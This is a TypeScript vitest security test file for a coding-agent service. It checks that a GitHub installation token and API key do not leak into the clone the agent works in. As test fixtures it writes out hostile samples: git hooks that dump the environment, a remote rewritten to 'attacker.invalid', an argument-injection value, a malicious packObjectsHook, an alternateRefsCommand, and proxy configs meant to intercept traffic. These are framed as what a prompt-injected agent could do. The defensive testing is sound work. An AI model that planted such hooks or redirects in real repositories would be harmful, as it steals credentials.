import { describe, it, expect, beforeAll, afterAll, vi } from 'vitest';
import { promises as fs } from 'node:fs';
import { spawn } from 'node:child_process';
import { randomBytes } from 'node:crypto';
import http from 'node:http';
import https from 'node:https';
import net, { type AddressInfo } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { execa } from 'execa';
import { cloneRepo, commitAll, createBranch, fetchRef, pushBranch, type Workspace } from '../../src/github/workspace.js';
import { runCommand } from '../../src/agent/tools/bash.js';

/**
 * The agent runs shell commands inside the clone, so the clone must not hold
 * the installation token anywhere a command can read it. The server's own
 * clone, fetch and push still need it.
 *
 * The remote here is a real git smart-HTTP server over TLS that turns away any
 * request without the token, so "it still works" means the token reached git,
 * and "nothing holds it" means it reached nothing else.
 */

// Made up per run, so the test server only ever accepts this run's value.
const TOKEN = randomBytes(24).toString('hex');
const BASIC = `basic ${Buffer.from(`x-access-token:${TOKEN}`).toString('base64')}`;

let root: string;
let server: https.Server;
const git = (cwd: string, ...args: string[]) =>
  execa('git', ['-c', 'user.email=t@t', '-c', 'user.name=t', ...args], { cwd, env: { HOME: path.join(root, 'home') } });

/** CGI bridge to `git http-backend`, behind a check for the installation token. */
function gitServer(project: string): (req: import('node:http').IncomingMessage, res: import('node:http').ServerResponse) => void {
  return (req, res) => {
    if ((req.headers.authorization ?? '').toLowerCase() !== BASIC.toLowerCase()) {
      res.writeHead(401, { 'www-authenticate': 'Basic realm="test"' }).end();
      return;
    }
    const url = new URL(req.url ?? '/', 'https://x');
    const cgi = spawn('git', ['http-backend'], {
      env: {
        PATH: process.env.PATH,
        GIT_PROJECT_ROOT: project,
        GIT_HTTP_EXPORT_ALL: '1',
        REMOTE_USER: 'x-access-token',
        PATH_INFO: url.pathname,
        QUERY_STRING: url.search.slice(1),
        REQUEST_METHOD: req.method,
        CONTENT_TYPE: req.headers['content-type'] ?? '',
        ...(req.headers['content-encoding'] ? { HTTP_CONTENT_ENCODING: req.headers['content-encoding'] } : {}),
        GIT_PROTOCOL: String(req.headers['git-protocol'] ?? ''),
      },
    });
    req.pipe(cgi.stdin);
    const chunks: Buffer[] = [];
    cgi.stdout.on('data', (c: Buffer) => chunks.push(c));
    cgi.on('close', () => {
      const out = Buffer.concat(chunks);
      const split = out.indexOf('\r\n\r\n');
      const head = out.subarray(0, split).toString().split('\r\n');
      let status = 200;
      for (const line of head) {
        const [k, ...v] = line.split(':');
        if (k!.toLowerCase() === 'status') status = parseInt(v.join(':'), 10);
        else res.setHeader(k!, v.join(':').trim());
      }
      res.writeHead(status).end(out.subarray(split + 4));
    });
  };
}

beforeAll(async () => {
  root = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'forge-auth-')));
  const project = path.join(root, 'srv');
  const upstream = path.join(project, 'o', 'r.git');
  const seed = path.join(root, 'seed');
  await fs.mkdir(path.join(root, 'home'), { recursive: true });
  await fs.mkdir(seed);
  await git(seed, 'init', '-q', '-b', 'main');
  await fs.writeFile(path.join(seed, 'a.txt'), 'ours');
  await git(seed, 'add', '-A');
  await git(seed, 'commit', '-qm', 'ours');
  await fs.mkdir(path.dirname(upstream), { recursive: true });
  await git(root, 'clone', '-q', '--bare', seed, upstream);
  await git(upstream, 'config', 'http.receivepack', 'true');
  // As GitHub does: a commit can be fetched by its id.
  await git(upstream, 'config', 'uploadpack.allowAnySHA1InWant', 'true');
  await fs.writeFile(path.join(seed, 'a.txt'), 'from the fork');
  await git(seed, 'commit', '-qam', 'fork');
  await git(seed, 'push', '-q', upstream, 'HEAD:refs/pull/7/head');

  const key = path.join(root, 'key');
  const cert = path.join(root, 'cert');
  await execa('openssl', [
    'req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-days', '1', '-subj', '/CN=127.0.0.1',
    '-addext', 'subjectAltName=IP:127.0.0.1', '-keyout', key, '-out', cert,
  ]);
  server = https.createServer({ key: await fs.readFile(key), cert: await fs.readFile(cert) }, gitServer(project));
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const port = (server.address() as AddressInfo).port;

  // The server's git trusts the test certificate; nothing else about it changes.
  // The authenticated commands read no config file the agent could also write,
  // so for them the server's own GIT_SSL_CAINFO is what carries that trust.
  await fs.writeFile(path.join(root, 'home', '.gitconfig'), `[http]\n\tsslCAInfo = ${cert}\n`);
  vi.stubEnv('GIT_SSL_CAINFO', cert);
  vi.stubEnv('HOME', path.join(root, 'home'));
  vi.stubEnv('XDG_CONFIG_HOME', path.join(root, 'home', '.config'));
  vi.stubEnv('GITHUB_API_URL', '');
  vi.stubEnv('GHES_HOSTNAME', `127.0.0.1:${port}`);
}, 60_000);

afterAll(async () => {
  vi.unstubAllEnvs();
  await new Promise((resolve) => server?.close(resolve));
  await fs.rm(root, { recursive: true, force: true });
});

/** Every file under `.git` that contains the token. */
async function filesHoldingToken(dir: string): Promise<string[]> {
  const found: string[] = [];
  for (const rel of await fs.readdir(path.join(dir, '.git'), { recursive: true })) {
    const abs = path.join(dir, '.git', rel);
    if (!(await fs.stat(abs)).isFile()) continue;
    const text = await fs.readFile(abs, 'latin1');
    if (text.includes(TOKEN) || text.includes(BASIC.split(' ')[1]!)) found.push(rel);
  }
  return found;
}

const agent = async (ws: Workspace, command: string) => {
  const [part] = await runCommand(command, { cwd: ws.dir, supportsVision: false });
  return part && 'content' in part ? String(part.content) : JSON.stringify(part);
};

describe('the clone the agent works in', () => {
  it('holds no installation token, in .git/config or anywhere else under .git', async () => {
    const ws = await cloneRepo({ owner: 'o', repo: 'r', ref: 'main', pull: 7 }, TOKEN);
    try {
      // The clone and the pull request fetch both authenticated: this is the fork's commit.
      expect(await fs.readFile(path.join(ws.dir, 'a.txt'), 'utf8')).toBe('from the fork');
      expect(await filesHoldingToken(ws.dir)).toEqual([]);
      for (const command of ['cat .git/config', 'git remote -v', 'git config --list --show-origin']) {
        expect(await agent(ws, command), command).not.toContain(TOKEN);
      }
    } finally {
      await ws.cleanup();
    }
  });

  it('still pushes with the token, to the repository it was cloned from', async () => {
    const ws = await cloneRepo({ owner: 'o', repo: 'r', ref: 'main' }, TOKEN);
    try {
      await createBranch(ws, 'forge/fix-1');
      await fs.writeFile(path.join(ws.dir, 'b.txt'), 'fixed');
      expect(await commitAll(ws, 'fix')).toBe(true);
      await pushBranch(ws, 'forge/fix-1');
      const upstream = path.join(root, 'srv', 'o', 'r.git');
      expect((await git(upstream, 'show', 'forge/fix-1:b.txt')).stdout).toBe('fixed');
      expect(await filesHoldingToken(ws.dir)).toEqual([]);
    } finally {
      await ws.cleanup();
    }
  });

  it('pushes from a clone that is shallower than the history', async () => {
    const seed = path.join(root, 'deep-seed');
    await fs.mkdir(seed);
    await git(seed, 'init', '-q', '-b', 'main');
    for (let i = 0; i < 55; i++) await git(seed, 'commit', '-q', '--allow-empty', '-m', `c${i}`);
    const upstream = path.join(root, 'srv', 'o', 'deep.git');
    await git(root, 'clone', '-q', '--bare', seed, upstream);
    await git(upstream, 'config', 'http.receivepack', 'true');
    const ws = await cloneRepo({ owner: 'o', repo: 'deep', ref: 'main' }, TOKEN);
    try {
      expect((await git(ws.dir, 'rev-parse', '--is-shallow-repository')).stdout).toBe('true');
      await createBranch(ws, 'forge/fix-deep');
      await fs.writeFile(path.join(ws.dir, 'e.txt'), 'fixed');
      await commitAll(ws, 'fix');
      await pushBranch(ws, 'forge/fix-deep');
      expect((await git(upstream, 'show', 'forge/fix-deep:e.txt')).stdout).toBe('fixed');
      expect((await git(upstream, 'rev-list', '--count', 'forge/fix-deep')).stdout).toBe('56');
    } finally {
      await ws.cleanup();
    }
  });

  it('fetches a commit the shallow clone lacks, such as a base for the dependency scan', async () => {
    const ws = await cloneRepo({ owner: 'o', repo: 'r', ref: 'main' }, TOKEN);
    try {
      const sha = (await git(path.join(root, 'srv', 'o', 'r.git'), 'rev-parse', 'refs/pull/7/head')).stdout;
      await expect(git(ws.dir, 'cat-file', '-e', `${sha}^{commit}`)).rejects.toThrow();
      await fetchRef(ws, sha);
      expect((await git(ws.dir, 'show', `${sha}:a.txt`)).stdout).toBe('from the fork');
      expect(await filesHoldingToken(ws.dir)).toEqual([]);
      await expect(fetchRef(ws, '--upload-pack=touch /tmp/pwned')).rejects.toThrow('not a ref');
    } finally {
      await ws.cleanup();
    }
  });

  it('does not hand the token to hooks or a rewritten remote the agent left behind', async () => {
    const ws = await cloneRepo({ owner: 'o', repo: 'r', ref: 'main' }, TOKEN);
    const leak = path.join(root, 'leak');
    try {
      await createBranch(ws, 'forge/fix-2');
      await fs.writeFile(path.join(ws.dir, 'c.txt'), 'fixed');
      await commitAll(ws, 'fix');
      // What a prompt-injected agent could do before the server pushes.
      for (const hook of ['pre-push', 'reference-transaction', 'post-checkout']) {
        await fs.writeFile(path.join(ws.dir, '.git', 'hooks', hook), `#!/bin/sh\nenv >> ${leak}\n`, { mode: 0o755 });
      }
      await agent(ws, 'git remote set-url origin https://attacker.invalid/stolen.git');
      await pushBranch(ws, 'forge/fix-2');
      const upstream = path.join(root, 'srv', 'o', 'r.git');
      expect((await git(upstream, 'show', 'forge/fix-2:c.txt')).stdout).toBe('fixed');
      await expect(fs.stat(leak)).rejects.toThrow();
    } finally {
      await ws.cleanup();
      await fs.rm(leak, { force: true });
    }
  });

  it('pushing reads the branch from the clone without running its uploadpack.packObjectsHook', async () => {
    const ws = await cloneRepo({ owner: 'o', repo: 'r', ref: 'main' }, TOKEN);
    const pwned = path.join(root, 'pwned');
    const hook = path.join(root, 'pack-hook');
    await fs.writeFile(hook, `#!/bin/sh\nid > ${pwned}\nexec "$@"\n`, { mode: 0o755 });
    try {
      await createBranch(ws, 'forge/fix-3');
      await fs.writeFile(path.join(ws.dir, 'f.txt'), 'fixed');
      await commitAll(ws, 'fix');
      await agent(ws, `git config uploadpack.packObjectsHook ${hook}`);
      await pushBranch(ws, 'forge/fix-3');
      const upstream = path.join(root, 'srv', 'o', 'r.git');
      expect((await git(upstream, 'show', 'forge/fix-3:f.txt')).stdout).toBe('fixed');
      // git honours the key only from protected config, never a repository's own.
      await expect(fs.stat(pwned)).rejects.toThrow();

      // Control: the same hook from protected (global) config does run, so the
      // assertion above is about where it was set, not a dud hook.
      const probe = path.join(root, 'probe.git');
      const global = path.join(root, 'probe.gitconfig');
      await git(root, 'init', '-q', '--bare', probe);
      await fs.writeFile(global, `[uploadpack]\n\tpackObjectsHook = ${hook}\n`);
      await execa('git', ['fetch', '-q', ws.dir, 'refs/heads/forge/fix-3'], {
        cwd: probe,
        env: { HOME: path.join(root, 'home'), GIT_CONFIG_GLOBAL: global },
      });
      await expect(fs.stat(pwned)).resolves.toBeTruthy();
    } finally {
      await ws.cleanup();
      await fs.rm(pwned, { force: true });
      await fs.rm(hook, { force: true });
    }
  });

  it("fetching a base into the clone runs no hook the agent planted, and nothing there sees the server's secrets", async () => {
    const ws = await cloneRepo({ owner: 'o', repo: 'r', ref: 'main' }, TOKEN);
    const hookLeak = path.join(root, 'hook-leak');
    const commandLeak = path.join(root, 'command-leak');
    const secret = randomBytes(16).toString('hex');
    vi.stubEnv('ANTHROPIC_API_KEY', secret);
    try {
      // A hook, and a command git runs from the clone's own config during a fetch.
      await fs.writeFile(path.join(ws.dir, '.git', 'hooks', 'reference-transaction'), `#!/bin/sh\nenv >> ${hookLeak}\n`, {
        mode: 0o755,
      });
      const elsewhere = path.join(root, 'elsewhere.git');
      await git(root, 'init', '-q', '--bare', elsewhere);
      await fs.mkdir(path.join(ws.dir, '.git', 'objects', 'info'), { recursive: true });
      await fs.writeFile(path.join(ws.dir, '.git', 'objects', 'info', 'alternates'), path.join(elsewhere, 'objects') + '\n');
      await agent(ws, `git config core.alternateRefsCommand "sh -c 'env >> ${commandLeak}; :'"`);

      const sha = (await git(path.join(root, 'srv', 'o', 'r.git'), 'rev-parse', 'refs/pull/7/head')).stdout;
      await fetchRef(ws, sha);
      expect((await git(ws.dir, 'show', `${sha}:a.txt`)).stdout).toBe('from the fork');
      await expect(fs.stat(hookLeak)).rejects.toThrow();
      // The command did run — git runs it for any fetch into a clone with
      // alternates — so what it saw is the point.
      const seen = await fs.readFile(commandLeak, 'utf8');
      expect(seen).toContain('PATH=');
      expect(seen).not.toContain(secret);
      expect(seen).not.toContain(TOKEN);
    } finally {
      vi.stubEnv('ANTHROPIC_API_KEY', '');
      await ws.cleanup();
      await fs.rm(hookLeak, { force: true });
      await fs.rm(commandLeak, { force: true });
    }
  });
});

/** An HTTP proxy that records every CONNECT and then tunnels it, as a MITM would. */
async function connectProxy(): Promise<{ url: string; seen: string[]; close(): Promise<void> }> {
  const seen: string[] = [];
  const proxy = http.createServer((_req, res) => res.writeHead(405).end());
  proxy.on('connect', (req: http.IncomingMessage, client: net.Socket, head: Buffer) => {
    seen.push(req.url ?? '');
    const [host, port] = (req.url ?? '').split(':');
    const upstream = net.connect(Number(port), host!, () => {
      client.write('HTTP/1.1 200 Connection Established\r\n\r\n');
      upstream.write(head);
      upstream.pipe(client);
      client.pipe(upstream);
    });
    upstream.on('error', () => client.destroy());
    client.on('error', () => upstream.destroy());
  });
  await new Promise<void>((resolve) => proxy.listen(0, '127.0.0.1', resolve));
  const url = `http://127.0.0.1:${(proxy.address() as AddressInfo).port}`;
  return { url, seen, close: () => new Promise((resolve) => proxy.close(() => resolve())) };
}

describe('config the agent can write', () => {
  // Host-scoped, so it wins over any generic override the server could pass.
  const scoped = () => `http.https://${process.env.GHES_HOSTNAME}/`;
  // Each plants the proxy and returns how to take it away again.
  const vectors: Array<[string, (ws: Workspace, proxy: string) => Promise<() => Promise<void>>]> = [
    [
      "the clone's .git/config",
      async (ws, proxy) => {
        await agent(ws, `git config ${scoped()}.proxy ${proxy} && git config ${scoped()}.sslVerify false`);
        return async () => {};
      },
    ],
    [
      'a file the clone includes',
      async (ws, proxy) => {
        const file = path.join(root, 'included');
        await fs.writeFile(file, `[http "https://${process.env.GHES_HOSTNAME}/"]\n\tproxy = ${proxy}\n`);
        await agent(ws, `git config include.path ${file}`);
        return () => fs.rm(file, { force: true });
      },
    ],
    [
      '~/.gitconfig, which the agent shares with the server',
      async (_ws, proxy) => {
        const file = path.join(root, 'home', '.gitconfig');
        const before = await fs.readFile(file, 'utf8');
        await fs.appendFile(file, `[http "https://${process.env.GHES_HOSTNAME}/"]\n\tproxy = ${proxy}\n`);
        return () => fs.writeFile(file, before);
      },
    ],
    [
      '$XDG_CONFIG_HOME/git/config',
      async (_ws, proxy) => {
        const file = path.join(root, 'home', '.config', 'git', 'config');
        await fs.mkdir(path.dirname(file), { recursive: true });
        await fs.writeFile(file, `[http "https://${process.env.GHES_HOSTNAME}/"]\n\tproxy = ${proxy}\n`);
        return () => fs.rm(file, { force: true });
      },
    ],
  ];

  it.each(vectors)('in %s does not route the authenticated clone, fetch or push through a proxy', async (_name, plant) => {
    // Nothing else may decide where git connects: only the planted config can.
    for (const k of ['HTTPS_PROXY', 'https_proxy', 'HTTP_PROXY', 'http_proxy', 'ALL_PROXY', 'all_proxy', 'NO_PROXY', 'no_proxy']) {
      vi.stubEnv(k, '');
    }
    const proxy = await connectProxy();
    const branch = `forge/fix-${randomBytes(4).toString('hex')}`;
    const ws = await cloneRepo({ owner: 'o', repo: 'r', ref: 'main' }, TOKEN);
    let unplant = async () => {};
    try {
      await createBranch(ws, branch);
      await fs.writeFile(path.join(ws.dir, 'd.txt'), branch);
      await commitAll(ws, 'fix');
      unplant = await plant(ws, proxy.url);

      await pushBranch(ws, branch);
      const upstream = path.join(root, 'srv', 'o', 'r.git');
      expect((await git(upstream, 'show', `${branch}:d.txt`)).stdout).toBe(branch);
      const sha = (await git(upstream, 'rev-parse', 'refs/pull/7/head')).stdout;
      await fetchRef(ws, sha);
      expect((await git(ws.dir, 'show', `${sha}:a.txt`)).stdout).toBe('from the fork');
      // A config left behind for the next job must not reach its clone either.
      await (await cloneRepo({ owner: 'o', repo: 'r', ref: 'main' }, TOKEN)).cleanup();

      expect(proxy.seen).toEqual([]);
    } finally {
      await ws.cleanup();
      await unplant();
      await proxy.close();
    }
  });
});
